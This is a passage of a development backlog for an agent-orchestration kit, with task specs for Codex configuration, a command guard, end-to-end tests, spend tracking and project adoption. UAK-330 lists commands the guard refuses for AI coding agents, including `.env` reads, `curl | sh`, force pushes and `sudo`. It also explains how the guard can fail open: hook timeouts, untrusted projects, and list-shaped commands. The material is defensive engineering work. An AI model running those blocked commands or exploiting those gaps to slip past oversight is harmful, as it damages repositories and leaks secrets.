- **Acceptance:** what was seen (read on 2026-12-06 against Codex's documentation at learn.chatgpt.com, where every developers.openai.com/codex page now redirects; latest stable Codex 0.174.0 of 2026-12-04): every generated `.codex/agents/*.toml` sets `sandbox_mode` (`read-only` for the scout and the critic), but the subagents page says `sandbox_mode`, `approval_policy` and `mcp_servers` cannot be set per agent, so the read-only agents are not read-only under Codex; the models page lists gpt-6.2-astra, gpt-6.2-sol, gpt-6-astra, gpt-6.1-sol, gpt-6.1-terra and gpt-6-luna with no `-codex` names and the 5.x family retired, while `TIERS`, the comment of codex.*.toml ("the GPT-5.6 rollout") and three rows of COSTS.md still offer GPT-5.6 models; the other keys the kit writes (`model`, `model_reasoning_effort`, `[agents]` with `max_concurrent_threads_per_session`, `default_subagent_model`, `default_subagent_reasoning_effort`, `[mcp_servers.uak]` with `command`, `args`, `startup_timeout_sec`, `tool_timeout_sec`) are in the configuration reference. Nothing in the kit has ever loaded these files in a real Codex, after (offline, proved here and in CI): the test reads codex.sprint.toml, codex.marathon.toml and every `.codex/agents/*.toml` (Python's `tomllib`; on a Python older than 3.11 the case prints SKIP with that reason and the file's result line counts it) and checks every key and value against a copy of Codex's own schema, `codex-rs/core/config.schema.json`, kept at kit/.uak/tests/fixtures/codex-config.schema.json with the commit and the date it was taken written in the test (a small checker of types, enums and known keys: no new dependency); an agent file has `name`, `description` and `developer_instructions` and none of the three keys an agent cannot set. The generator stops writing `sandbox_mode` for Codex; a read-only agent's instructions say it must not edit and that Codex does not enforce it (said in ORCHESTRATION.md). `python3 scripts/gen_harness.py --check` passes, models: every model the kit names for Codex is on the models page on the day of the hand-in; the hand-in cites the page and proposes the tier of each, and `TIERS`, `tier_class` of the guard and COSTS.md change together (rule 7 of the repository's AGENTS.md); the GPT-5.6 rows and comment go. Whether balanced and strong move to the 6.2 models is the human's call before the hand-in (a price change), `scripts/codex_proof.py` is the one command a person runs on a computer with Codex installed and signed in: `python3 scripts/codex_proof.py STEP` (Python 3.8 or newer, Git, Bash; nothing from any other machine), where STEP is the name of a file in `scripts/codex_proof_steps/` (each later task adds its own file; the runner finds them by name, so no two tasks edit one table). It prints a short block and writes `~/uak-codex-proof/STEP-SHORTSHA.json`: the Codex version (`codex --version`), the kit commit, the system, what ran, pass or fail per step with the reason, seconds and token counts. The writer takes only the keys of a fixed schema, each value a number, `pass`/`fail`/`skip`, or a short text of letters, digits and `. _ : / -`; it refuses, and writes nothing, when a value holds an e-mail address, an absolute path, anything the kit's secret scan holds back, or text read from Codex's auth file; the test feeds it each of those (key-shaped values built from pieces, never one literal) and a valid result, step `config` (this task): makes a throwaway Git folder, installs the kit there with `--harness codex`, runs Codex with the documented flags only, first `codex --help` and `codex exec --help` (both recorded) to confirm `--trust`, `--json` and `--sandbox` exist on the installed version, then: `codex login status` (exit code only), `codex mcp list --json` in the folder (the `uak` server is listed), and one `codex exec --trust --json` in the folder with a recording hook added beside the kit's hooks, so the result says, for SessionStart, UserPromptSubmit, PreToolUse (a `git status`), PostToolUse, SubagentStart and Stop, whether the hook ran and the key names and JSON types of its payload (values are not kept; for PreToolUse whether `tool_input.command` is a string or a list). UAK-330 and UAK-332 build on this record, offline twin (proved here and in CI): the same step runs against a stand-in `codex` on PATH that answers the documented commands and replays a recorded payload; the test checks the block, the file and the refusals of the writer. What only the Codex computer proves: that today's Codex loads the project's config, agents, MCP server and hooks, and what its hook payloads look like, one task on purpose, though it holds more than four files that are not tests: the six agent files are generated by `scripts/gen_harness.py` from one change of `codex()` and `TIERS`, the two settings files differ by two lines, and rule 7 of the repository's AGENTS.md wants `TIERS`, `tier_class` and COSTS.md changed together, hand-in steps, in order: the author hands in the offline proof and sends `uak msg human --kind request "run python3 scripts/codex_proof.py config on branch feat/uak-329 at SHA"`; the owner runs it on the Codex computer (preamble, "On the Codex computer") and pastes the block on the pull request; the author adds it to the evidence of `uak done` (`--note`), and the reviewer approves only when the block's kit commit is the Task-Tip under review (a later push needs a new run). Until then the task says "offline only", never "verified with Codex"
- **Tests:** codex_toml_matches_the_schema, agents_set_no_per_agent_sandbox, models_are_on_the_documented_list, the_writer_refuses_secrets_paths_and_accounts, the_config_step_runs_against_a_stand_in, generated_files_are_current
- **Verify:** `python3 kit/.uak/tests/test_codex_config_truth.py && python3 kit/.uak/tests/test_harness_commands.py && python3 scripts/gen_harness.py --check`
- **Next step:** `TIERS` and `codex()` in scripts/gen_harness.py; the schema at https://raw.githubusercontent.com/openai/codex/main/codex-rs/core/config.schema.json (take it at a pinned commit)

## UAK-330 · Under Codex every rule of the guard has a layer that refuses it, and setup installs it

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-327, UAK-329
- **Paths:** kit/.codex/hooks.json, kit/.codex/rules/uak.rules, install.sh#new:block:codex-rules, kit/.uak/bin/doctor, kit/.uak/bin/guard#json_field_var, kit/.uak/docs/SECURITY.md#new:block:codex, scripts/codex_proof_steps/guard.py, kit/.uak/tests/test_codex_protection_layers.py, kit/.uak/tests/timings/test_codex_protection_layers.txt
- **Reads:** kit/.uak/bin/guard, kit/.uak/bin/hook, kit/.githooks/pre-push, kit/.githooks/commit-msg, kit/.githooks/pre-commit, kit/.uak/tests/test_v41.py, kit/.uak/tests/test_prompt_block_words.py, scripts/codex_proof.py
- **Test-First:** yes
- **Acceptance:** what was seen (read on 2026-12-06; Codex hooks page learn.chatgpt.com/docs/hooks, rules page learn.chatgpt.com/docs/agent-configuration/rules, changelog learn.chatgpt.com/docs/changelog): Codex has PreToolUse hooks that refuse with exit 2 and a reason on stderr (or `permissionDecision: "deny"`), and the kit ships `.codex/hooks.json` running the guard. Three things make that weaker than in Claude Code: (1) a hook that fails or times out lets the command run unless the hook says `onFailure = "block"` (changelog of 0.173.0; the hooks page does not say it yet), and the kit's file does not; (2) project hooks, rules and MCP servers load only in a project the person marked trusted, and each hook only after the person approved it in `/hooks` (its trust is tied to its hash), while `doctor` only prints an "ok" reminder; (3) the guard reads `tool_input.command` as a string, and whether Codex's shell tool sends a string or a list is not documented (a list reads as an empty command, which passes). The kit ships no `.codex/rules`, Codex's second refusal layer (`prefix_rule(…, decision="forbidden")`), which does not depend on a hook. `hook wrap codex` answers PreToolUse with `permissionDecision: "allow"`; whether that skips Codex's own approval, or wins over the guard's refusal, is not documented, after: a table in the test, one row per refusal of the guard (force push and mirror, remote delete, push to the base and to claims, `reset --hard`, `clean -f`, `branch -D`, `worktree remove --force`, `--no-verify` and UAK-327's hooks-path forms, the commit and pull-request AI lines, a variable of UAK-326, `.env` reads, `sudo`, `pkill -f`, `curl | sh`, publishing, `gh pr merge`), and per row the layers that refuse it in a Codex project: the guard through Codex's hook, the rules file, the git hooks (pre-commit, commit-msg, pre-push: installed through `core.hooksPath` whatever the harness), the merge gate, CI, and the forge's protection of the base. A row whose only layer is the guard says so in SECURITY.md's Codex block, with what a person loses when the project is not trusted (the local destructive commands: `reset --hard`, `branch -D`, `worktree remove --force`, `clean -f`), the guard's hook entry and the prompt hook in kit/.codex/hooks.json carry the documented setting that blocks on failure (its exact key confirmed by UAK-329's `codex --help` record and the hooks page on the day; the hand-in cites it); kit/.codex/rules/uak.rules forbids the common spellings of each git row (the hand-in shows `codex execpolicy check` for each, from the Codex computer) and install.sh places it beside hooks.json for a Codex install; when UAK-329's record shows the command as a list, `json_field_var` reads a list's strings joined as the shell would, so the guard sees the command, `doctor` in a project with `.codex/`: FAIL when the person's Codex configuration (`$CODEX_HOME/config.toml`, else `~/.codex/config.toml`) does not mark this project's root trusted, with the one line that does; WARN when `codex --version` is older than the version that has the block-on-failure setting; neither when Codex is not installed (a line says the checks did not run). The old "ok: trust this project once" line goes, when the record of UAK-329 shows that `wrap`'s "allow" wins over the guard's refusal or skips Codex's approval, the wrap entry leaves kit/.codex/hooks.json and the hand-in says what Codex users lose (the output cap), offline twin (proved here and in CI): each row is played through git in a throwaway project installed with `--harness codex` (the git hooks refuse what they cover, as a Codex session's shell would meet them) and through `guard bash` with the payload shape UAK-329 recorded; the rules file is parsed and every git row has a rule; doctor's trust check runs against a written CODEX_HOME. What only the Codex computer proves: step `guard` asks Codex (`codex exec --trust`) to run each forbidden command of the table in a throwaway project and records, per row, refused or run and by which layer, and runs `codex execpolicy check` on each; a row that runs is a fail, one task on purpose, though it holds six files that are not tests: each is one layer of the same table, and the table is only true when every layer it names is installed and tested together, hand-in steps: as UAK-329, with step `guard` on branch feat/uak-330; the result block is on the pull request before the review
- **Tests:** every_guard_rule_has_a_layer_under_codex, git_hooks_refuse_their_rows_in_a_codex_install, the_guard_reads_codex_payload_shape, rules_file_covers_every_git_row, doctor_fails_an_untrusted_codex_project, hooks_block_on_failure, the_guard_step_runs_against_a_stand_in
- **Verify:** `python3 kit/.uak/tests/test_codex_protection_layers.py && python3 kit/.uak/tests/test_v41.py`
- **Next step:** the PreToolUse entries of kit/.codex/hooks.json; the `[ ! -e "$top_d/.codex/config.toml" ] || ok "Codex: trust …"` line of kit/.uak/bin/doctor

## UAK-331 · Codex works as an author and as a reviewer of a real task, through claims, review and the gate, and it is measured

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-329
- **Paths:** scripts/codex_proof_steps/e2e.py, kit/.uak/tests/test_codex_end_to_end.py, kit/.uak/tests/timings/test_codex_end_to_end.txt
- **Reads:** scripts/codex_proof.py, kit/.uak/bin/lib/planning.py, kit/.uak/bin/demo, kit/.uak/bin/wt, kit/.uak/tests/test_demo.py, kit/.uak/tests/test_hack.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-06): no run of the kit has ever had Codex do a whole task. Setup's planner runs `codex exec --json` (planning.py) and the docs say Codex reads AGENTS.md, but nobody has seen a Codex session follow `uak next`, claim, work test-first, hand in, and a second Codex session review it, after: step `e2e` builds a throwaway fixture project (not the kit's own claims: a failed experiment there would leave a claim, a branch, events and black-box lines on the real board, and the kit's own gate runs a four-minute suite), installs the kit with `--harness codex`, publishes a one-task plan (a small function and its test), and runs two non-interactive Codex sessions with documented flags (`codex exec --trust --json --sandbox workspace-write`, and the folder of the project's Git data added as setup does): an author identity told only "read AGENTS.md and do the next task" and, after it hands in, a reviewer identity told only "review the task waiting for you". The result records, per step, pass or fail: `uak next` ran, the claim exists, a red was recorded (`uak red`), Verify is green, `uak done` handed it in, the reviewer's verdict exists with another identity than the author, and the gate merged it (`uak merge`, Merge-Engine local); and, measured, the seconds of each session and its tokens from the `turn.completed` events of `--json` (input, cached input, output, reasoning), two runs of the same step: by default the fixture's remote is a bare repository in a temporary folder (no account touched); with `--forge OWNER/REPO` it is an empty throwaway repository the person created by hand on GitHub (preamble), the author opens the pull request with the person's own `gh` login, and the result adds the pull request's number and state. Nothing of the kit's own repository is written by either run, offline twin (proved here and in CI): the same step runs with a stand-in `codex` on PATH that, for each prompt, runs the commands a session runs (the stand-in's script is in the test, readable) and prints `--json` events with a usage block; the test checks every step of the result and that the tokens and seconds are read from the events. What only the Codex computer proves: that a real Codex session, given only AGENTS.md, finds and follows the kit's commands, and how long and how many tokens it took. A step that a real session fails is a finding for the hand-in, with the session's last message (cleaned by the writer's rules), not a reason to change the prompt until it passes, hand-in steps: as UAK-329, with step `e2e` run twice (without and with `--forge`) on branch feat/uak-331; both blocks on the pull request before the review
- **Tests:** the_fixture_is_not_the_kits_claims, a_stand_in_author_and_reviewer_reach_the_merge, the_reviewer_is_another_identity, tokens_and_seconds_come_from_the_events, a_failed_step_is_recorded_not_hidden
- **Verify:** `python3 kit/.uak/tests/test_codex_end_to_end.py`
- **Next step:** how kit/.uak/bin/demo builds its throwaway project and remote; `planner_command` of kit/.uak/bin/lib/planning.py for the Codex flags

## UAK-332 · A Codex session is recorded as Codex with its model, and its spend reaches tokens, pace and the dashboard, without the agent doing anything

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-308, UAK-329
- **Paths:** kit/.uak/bin/hook, kit/.uak/bin/bb#harness, kit/.uak/bin/lib/ledger.sh#ledger_end, kit/.uak/bin/lib/ledger_py.py#_harness, kit/.uak/bin/tokens#scan_local, kit/.uak/bin/pace#from_codex, scripts/codex_proof_steps/measure.py, kit/.uak/tests/test_codex_identity_measure.py, kit/.uak/tests/timings/test_codex_identity_measure.txt
- **Reads:** kit/.uak/bin/lib/dash.py#harnesses, kit/.uak/bin/stats, kit/.uak/tests/test_v5.py, kit/.uak/tests/test_tokens_coverage.py, scripts/codex_proof.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-06): the kit tells a Codex session by `CODEX_SANDBOX`, `CODEX_THREAD_ID` or `CODEX_HOME` (bin/bb `harness`, bin/hook's session start, lib/ledger.sh, lib/ledger_py.py). Codex's source (codex-rs/core/src/exec_env.rs and spawn.rs, main branch, read 2026-12-06) sets `CODEX_SESSION_ID` and `CODEX_VERSION` for every command, `CODEX_THREAD_ID` only when there is a thread, and no code that sets `CODEX_SANDBOX` was found; `CODEX_HOME` is usually unset. So a Codex session may be recorded as "other" unless its SessionStart payload names a gpt model. `uak tokens` and `uak pace` read `token_count` events of `~/.codex/sessions/**/rollout-*.jsonl` (`total_token_usage`, `rate_limits` with `used_percent`, `window_minutes`, `resets_at`); the source has that event, but that it is written into the rollout files is not documented. COSTS.md says Pro has "no five-hour limit" (pricing page, read 2026-12-06), so pace must read a weekly window alone, after: the four places read one rule, `CODEX_SESSION_ID` and `CODEX_VERSION` first, then today's names, in the same order everywhere (a table in the test sets each variable alone and checks the four answer `codex`, and that Claude Code's `CLAUDECODE` still wins); the session start keeps the model from the payload as today; `UAK_HARNESS` and `UAK_MODEL` given by a person still win, with a rollout file as UAK-329's record and step `measure` show it (a fixture built from the recorded key names, values invented), `uak tokens --by harness` counts the Codex session's tokens on its task, and `uak pace` reads a weekly-only window (no five-hour window) as one window and says so; a rollout with no `token_count` gives one line that says the Codex data was not found, never a zero spend, the dashboard's data and `uak stats` show the Codex agent with harness `codex` and its model (the test reads `harnesses` of dash.py on a fixture task with a Codex participant), offline twin (proved here and in CI): every case above with variables and files the test writes. What only the Codex computer proves: step `measure` runs one short `codex exec --trust` session that runs `bash .uak/bin/uak next` in a fixture, then records the harness and model on the event `uak` wrote (without anyone setting them), whether the rollout file of that session holds `token_count` and `rate_limits`, and what `uak tokens --json` and `uak pace --json` read from it (numbers only), one task on purpose, though it holds seven files that are not tests: four of them change one line each (the same detection rule in four places that must agree), and the other two read the same Codex record, hand-in steps: as UAK-329, with step `measure` on branch feat/uak-332
- **Tests:** codex_is_told_by_its_session_variables, the_four_places_answer_alike, tokens_count_a_codex_session_on_its_task, pace_reads_a_weekly_only_window, missing_codex_data_is_said, the_dashboard_shows_codex_and_its_model
- **Verify:** `python3 kit/.uak/tests/test_codex_identity_measure.py && python3 kit/.uak/tests/test_v5.py`
- **Next step:** the `elif [ -n "${CODEX_SANDBOX:-}…` lines (bin/bb `harness`, bin/hook session start, `ledger_end`) and `_harness` in kit/.uak/bin/lib/ledger_py.py

## UAK-333 · The Codex quick start is short, and every command in it is run by a test

- **Type:** docs
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-330, UAK-331
- **Paths:** docs/GUIDE.md#new:block:codex-quickstart, scripts/codex_proof_steps/quickstart.py, kit/.uak/tests/test_codex_quickstart.py, kit/.uak/tests/timings/test_codex_quickstart.txt
- **Reads:** README.md, docs/REFERENCE.md, kit/.uak/tests/test_readme.py, install.sh, kit/.uak/bin/doctor, scripts/codex_proof.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-06): the guide has two sentences for Codex (docs/GUIDE.md: `$uak-setup` and `$uak-plan`, and that Codex reads AGENTS.md) and nothing on trusting the project, approving the hooks in `/hooks`, or the Codex version the kit needs; a project that is not trusted runs with no guard (UAK-330), after: one block in docs/GUIDE.md, "With Codex", of at most 15 lines: install the kit with `--harness codex`, trust the project and approve its hooks (the exact lines UAK-330's doctor prints), `bash .uak/bin/doctor` with no FAIL, then `$uak-start` and the first claim. Every shell command in the block is copied by the test from the block itself (not from a second copy), and run in a throwaway project with a stand-in `codex` where Codex is needed; a command that changes or disappears makes the test red, offline twin (proved here and in CI): the block's commands run as above. What only the Codex computer proves: step `quickstart` runs the same commands with the real Codex, in order, in a throwaway project, and records pass or fail per line, hand-in steps: as UAK-329, with step `quickstart` on branch feat/uak-333
- **Tests:** the_codex_block_is_at_most_fifteen_lines, every_command_of_the_block_runs, the_block_names_trust_and_hooks
- **Verify:** `python3 kit/.uak/tests/test_codex_quickstart.py && python3 kit/.uak/tests/test_readme.py`
- **Next step:** the paragraph of docs/GUIDE.md that starts "Then, in your coding tool"; the block goes after it

## Not in this plan (v7.0.1)

From the follow-ups of 3 to 6 December (followups-3), left out to finish v7.0; each stays recorded there with its number.
- Security left for later: the guard reading credential paths and env dumps in any command (I15, 24, 25); AI lines in tag messages and git notes, `gh pr create --body "$(cat f)"`, `gh api -f body=` (86); `LAND_WHY` of `land` printing what the forge answered raw (review-merge.sh line 3062); a private-key header written with other spaces (52); `https://user:password@host` and bare tokens in black-box lines (H3, 85); `suppressOriginalPrompt` of the prompt hook (78, 94); the prompt hook failing open on a timeout (68); a Codex session in a project whose hooks did not load being told so by `uak next` (found while writing UAK-330).
- Engine and product: one `uak integrate` starting about 3,000 git processes (72); the EXIT trap of lib/ledger.sh cutting a script's own cleanup (77); bb's quadratic `clean()` (82); `mkdir`-lock lint gaps (80); the region reader cut at a `}` in column 0 (88); `uak status` writing on a read (I10); known-files.txt and the merge driver (I11); the other engine oddities (100, 101).
- Tests and CI: the flaky cases (34, 59, 89, 102); timing files below the measured run (22, 43, 53, 64, 69, 87); test gaps named by reviews (49, 61, 79, 92, 95, 96, 97); main's CI runs (70).
- Words and docs: CLI.md and WHY.md rows (42, 62, 63, 74); hint and refusal sentences (H1, H5, H6, 29, 41, 71); installer lines (G, 26, 67); the setup page and the clock (D, 38, H7, 21); Windows traps for authors (16).
## UAK-334 · One read-only reader says what an existing project already has, and the setup page uses it

- **Type:** feature
- **Priority:** P0
- **Estimate:** 5 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/adopt_read.py, kit/.uak/bin/lib/setup.py#detect_project, kit/.uak/tests/test_adopt_read.py, kit/.uak/tests/timings/test_adopt_read.txt
- **Reads:** kit/.uak/bin/lib/config.sh, kit/.uak/bin/deploy, kit/.uak/bin/doctor, install.sh, kit/.uak/tests/test_setup_first_run.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1): `detect_project` in lib/setup.py (the first screen of the setup page) reads only the root: the test script of package.json, pyproject.toml, go.mod, Cargo.toml, pom.xml, a Makefile `test:`; the stack only from the root package.json ("expo", "next"), so the project above (Express in server/, Vite in web/) gives stack "" and tests "npm test"; hooks only husky, lefthook or `.pre-commit-config.yaml`, never an own hook in `.git/hooks` or a set `core.hooksPath`; CI only "GitHub Actions" or another name, never what it runs. The installer has no reader at all (`--stack` is given by hand; the run above said "stack none"), after: `python3 .uak/bin/lib/adopt_read.py ROOT` prints one JSON object and writes nothing (the test hashes every file of the project, `.git/config` and `.git/hooks/*` before and after). Its keys are the contract UAK-335 to UAK-338 build on, written in the file's docstring: `version` (1), `commits`, `dirty` (uncommitted changes to tracked files), `modules` (one per top-level folder and per workspace folder that holds code: `path` ending in `/`, `files`, `languages`, `stack` (express, vite, nextjs, fastapi, django, go, spring-boot, expo or ""), `test` (the command run from the root, or null)), `tests` (each `command`, `where`, `source`: "ci", "script" or "config"), `ci` (each `file`, `kind`: github, gitlab, circleci, azure or jenkins, and for GitHub Actions and GitLab the job ids and names and the `run:`/`script:` lines, read line by line with no YAML library), `hooks` (`manager`: husky, lefthook, pre-commit or "", `hooks_path`, `own`: the names of non-sample hooks in the git hooks folder), `agent_files` (AGENTS.md, CLAUDE.md, .claude/settings.json, .claude/CLAUDE.md, GEMINI.md, .cursor/rules/, .github/copilot-instructions.md that exist), `pr_template`, `shared` (the files that match the kit's shared resources, `UAK_SHARED_RES` of lib/config.sh: lock files, workflows, migrations), `left_alone` (node_modules/, dist/, build/, vendor/, .venv/ and folders the project's .gitignore names), `tools_missing` (the first word of every test command not on PATH), `remote` (`forge` and `slug`, or null). Every path is relative to ROOT; no absolute path, user name or e-mail address is printed (the test checks), a test command the project's CI runs and that names a test tool (`npm test`, `pnpm test`, `pytest`, `go test`, `cargo test`, `mvn test`, `gradle test`, `make test`) is listed first; a package script next; a config (pytest.ini, `[tool.pytest]`) last. A workspace folder with its own `scripts.test` gets its own command (`npm --prefix server test`), `detect_project` returns the same keys and values as today for its fields (`repo`, `commits`, `hooks`, `ci`, `tests`, `stack`, `harness`, `kit_files`), now taken from the reader; an own hook in `.git/hooks` gives `hooks` "git hooks of its own"; the cases of test_setup_first_run.py pass unchanged, the test builds four projects in throwaway folders, each with history (three commits), a README, its own AGENTS.md or CLAUDE.md, its own CI file and an own hook: the Node monorepo above, a Python project with pytest, a Go project, and one with no tests at all; the reader's answer for each is a fixed expected JSON
- **Tests:** the_reader_writes_nothing, workspace_folders_get_their_stack_and_test, the_ci_command_comes_first, own_hooks_and_managers_are_found, shared_files_follow_the_kits_list, no_absolute_path_is_printed, setup_page_answers_as_before
- **Verify:** `python3 kit/.uak/tests/test_adopt_read.py && python3 kit/.uak/tests/test_setup_first_run.py`
- **Next step:** `detect_project` in kit/.uak/bin/lib/setup.py: its body moves into adopt_read.py, which it then calls

## UAK-335 · `install.sh --adopt` installs marathon into an existing project and changes no file that was there

- **Type:** feature
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-334, UAK-336, UAK-337, UAK-338
- **Paths:** install.sh#new:block:adopt, kit/.uak/bin/lib/adopt.sh, kit/.uak/tests/test_adopt_takes_over_nothing.py, kit/.uak/tests/timings/test_adopt_takes_over_nothing.txt
- **Reads:** install.sh, kit/CLAUDE.md, kit/AGENTS.md, kit/.uak/bin/lib/settings_merge.py, kit/.uak/bin/lib/adopt_read.py, kit/.uak/bin/lib/adopt_write.py, kit/.uak/bin/lib/adopt_checks.sh, kit/.uak/bin/lib/adopt_ci.sh, kit/.uak/tests/test_v41.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1, the run of the preamble): the installer printed "~ AGENTS.md exists: merge AGENTS.md.uak-new" and "~ CLAUDE.md is yours: kept at the root; the kit's text is in .claude/CLAUDE.md.uak-new", so no agent reads the kit's rules; it appended 13 lines to the team's .gitignore and 4 to a new .gitattributes; a second run on a project with its own `.claude/settings.json` printed "+ .claude/settings.json: attribution added" (`git diff --stat`: `.claude/settings.json | 5 +++++`) and `grep -c guard .claude/settings.json` gave 0 (5 in the `.uak-new`): the team's file was edited and the guard was not installed, with no word about the guard, after: `bash install.sh --adopt [--pilot PATHS] [--harness …] [--no-mcp] TARGET` is marathon (no `--mode` needed; `--mode sprint` with `--adopt` is refused: "adoption installs marathon; a hackathon starts a new repository with --mode sprint"). The new block at the top of install.sh hands the arguments to lib/adopt.sh. It refuses, with one line each and nothing written: a folder that is not a repository root, a repository with no commit ("nothing to adopt: install with --mode"), uncommitted changes to tracked files ("commit or stash first: adoption compares with HEAD"), a project that already has `.uak/bin` (without `--update`), how: adopt.sh clones HEAD into a temporary folder (`git clone --local`, its own `.git/config`), runs the plain installer there with the same options, then copies back only the files that do not exist in the project (tracked or not). A kit file whose place is taken, every `.uak-new`, and every change the installer made to an existing file (.gitignore, .gitattributes, `.claude/settings.json`, a workflow of the same name) become `.uak/adopt/proposed.patch`, one hunk per file, which `git apply --check` accepts on the project. The kit's AGENTS.md text goes to `.uak/AGENTS.kit.md`; when the project has no `.claude/CLAUDE.md`, the kit's Claude text goes there with `@../.uak/AGENTS.kit.md`; the one line that points the team's AGENTS.md at `.uak/AGENTS.kit.md` is a proposal. `.uak/installed-files.txt` lists only the files copied back. `.uak/ADOPTED` holds the date and the kit version, then, in order: UAK-334's reader, UAK-337's own checks, UAK-338's CI step, UAK-336's writer (with the proposals and the two steps' results), so the project gets its own .uak/PROJECT.md, `.uak/MAP.md`, its own .uak/OWNERS.md and `.uak/ADOPTION.md`; the last lines printed are the report's first lines and the one command that starts the work, git config: the project gains only `uak.*` keys, and `core.hooksPath=.uak/githooks` only when it had no hooks of any kind (no hooks path, no non-sample hook in the git hooks folder, no husky, lefthook or pre-commit file); otherwise the hooks stay as they are and the report says how the kit's are called (UAK-339 makes the kit's hooks run the team's own), `install.sh --update TARGET` on a project with `.uak/ADOPTED` goes the same way: the engine folders under `.uak/` are replaced as today (local patches saved, UAK-259), and no team file is touched; the proposals are written again, the test builds the project of the preamble in a throwaway folder (three commits, `node --test` tests, `.github/workflows/ci.yml`, an own `.git/hooks/pre-commit` that writes a mark file, README, AGENTS.md, CLAUDE.md, `.claude/settings.json`, a .gitignore, a PR template of 8 lines), runs `install.sh --adopt`, and shows: every file that existed, `.git/hooks/*` included, has the same bytes and mode; `git status --porcelain` lists only new paths (`??`), never ` M`; no `*.uak-new` exists anywhere; `proposed.patch` applies with `git apply --check` and holds the .gitignore lines, the settings hooks and the AGENTS.md pointer; a commit afterwards writes the own hook's mark file; the refusals above exit 2 and write nothing; `--update` keeps all of this true
- **Tests:** adoption_changes_no_existing_file, every_kit_edit_is_a_proposal_that_applies, kit_rules_reach_agents_without_editing_agents_md, own_hooks_still_run, adoption_refuses_what_it_cannot_do_safely, an_update_of_an_adopted_project_changes_nothing_of_the_team
- **Verify:** `python3 kit/.uak/tests/test_adopt_takes_over_nothing.py && python3 kit/.uak/tests/test_v41.py`
- **Next step:** install.sh after the `run_wizard` function: a block that finds `--adopt` among the arguments and runs `exec bash "$kit/.uak/bin/lib/adopt.sh" "$@"`; then `put` and `putsettings` in install.sh to see what a clone run will report

## UAK-336 · Adoption writes a short PROJECT.md, a map for a human to trim, and a report of what it left to the human

- **Type:** feature
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/adopt_write.py, kit/.uak/templates/PROJECT.adopt.md, kit/.uak/tests/test_adopt_project_and_map.py, kit/.uak/tests/timings/test_adopt_project_and_map.txt
- **Reads:** kit/.uak/templates/PROJECT.marathon.md, kit/.uak/templates/OWNERS.template.md, kit/.uak/bin/lib/config.sh, kit/.uak/bin/lib/lint.sh#lint_all, kit/.uak/docs/CLI.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-15, main 0349420e1): an install copies `templates/PROJECT.marathon.md` (66 lines, with `<product name>` and other placeholders to fill, `Plan-Channel: main`) and `templates/OWNERS.template.md`, whose 12 rows name HACK-001 and HACK-002 for files such as `app/main.py` and `uv.lock` whatever the project holds (`uak lint` says "owner not in TASKS" until a human deletes them). Two agent notes of 2026-12-02 and 2026-12-07 (harvest) say that with `Plan-Channel: main` a solo agent cannot claim a task until a human merges the backlog's pull request, after: `python3 .uak/bin/lib/adopt_write.py ROOT READER.json FACTS.json` (READER is UAK-334's contract; FACTS holds `pilot`, `proposals` (file, what), `check` (command and result, UAK-337), `ci` (UAK-338) and `secrets` (path, line, rule)) writes four new files and refuses to write over any that exists:, the project's .uak/PROJECT.md, of at most 40 lines, from PROJECT.adopt.md: one line of purpose that points to README.md (no text copied from it), `Mode: marathon`, `Plan-Channel: claims` (the plan is published on claims without a pull request), `Backlog-Approved: no`, `Test-First: yes`, `Pilot-Paths:` the `--pilot` value or `-`, and a commented `# Merge-Engine-Checks:` line with the CI job names the reader found, for the day the human turns `Merge-Engine: ci` on; no `<…>` placeholder is left; every key reads back through `uak_cfg` of lib/config.sh, `.uak/MAP.md`, for a human to trim: one row per module (path, files, languages, stack, test command or "none"); the shared files found, each with the OWNERS row to add once a task owns it; the folders left alone; the agent files found and what adoption did with each; a proposed pilot (one module that has a test command, the smallest), said as a proposal, the project's .uak/OWNERS.md, with the header of the template and no row (no row names a task that does not exist), `.uak/ADOPTION.md` of at most 60 lines: what was found, each proposal with the exact command that applies it (`git apply .uak/adopt/proposed.patch`, or the one line to add), what only the human decides (the pilot, the proposals, a secret finding, a red own check), and the next command, the test builds a Node monorepo project in a throwaway folder (history, own tests, own CI, own hook, README, AGENTS.md), installs the kit there plainly, removes the kit's PROJECT.md and OWNERS.md, writes a reader JSON and a facts JSON by hand, runs the writer, and checks each file above; then `uak lint` in that project prints no "owner not in TASKS"
- **Tests:** project_md_is_short_and_has_no_placeholder, plan_channel_is_claims_and_pilot_is_set, map_lists_modules_shared_files_and_a_pilot, owners_has_no_row_for_a_missing_task, the_report_says_every_proposal_with_its_command, the_writer_never_writes_over_a_file
- **Verify:** `python3 kit/.uak/tests/test_adopt_project_and_map.py`
- **Next step:** kit/.uak/templates/PROJECT.marathon.md's executable config block: the adopt template keeps its keys and drops the placeholders

## UAK-337 · The project's own test command becomes the product smoke that `uak done`, `/uak-ship` and the gate run

- **Type:** feature
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/adopt_checks.sh, kit/.uak/tests/test_adopt_own_checks.py, kit/.uak/tests/timings/test_adopt_own_checks.txt
- **Reads:** kit/.uak/bin/lib/smoke-init.sh, kit/.uak/bin/smoke, kit/.uak/bin/start, kit/.uak/bin/lib/review-merge.sh#rm_run_smoke, kit/.uak/tests/test_v59.py
- **Test-First:** yes
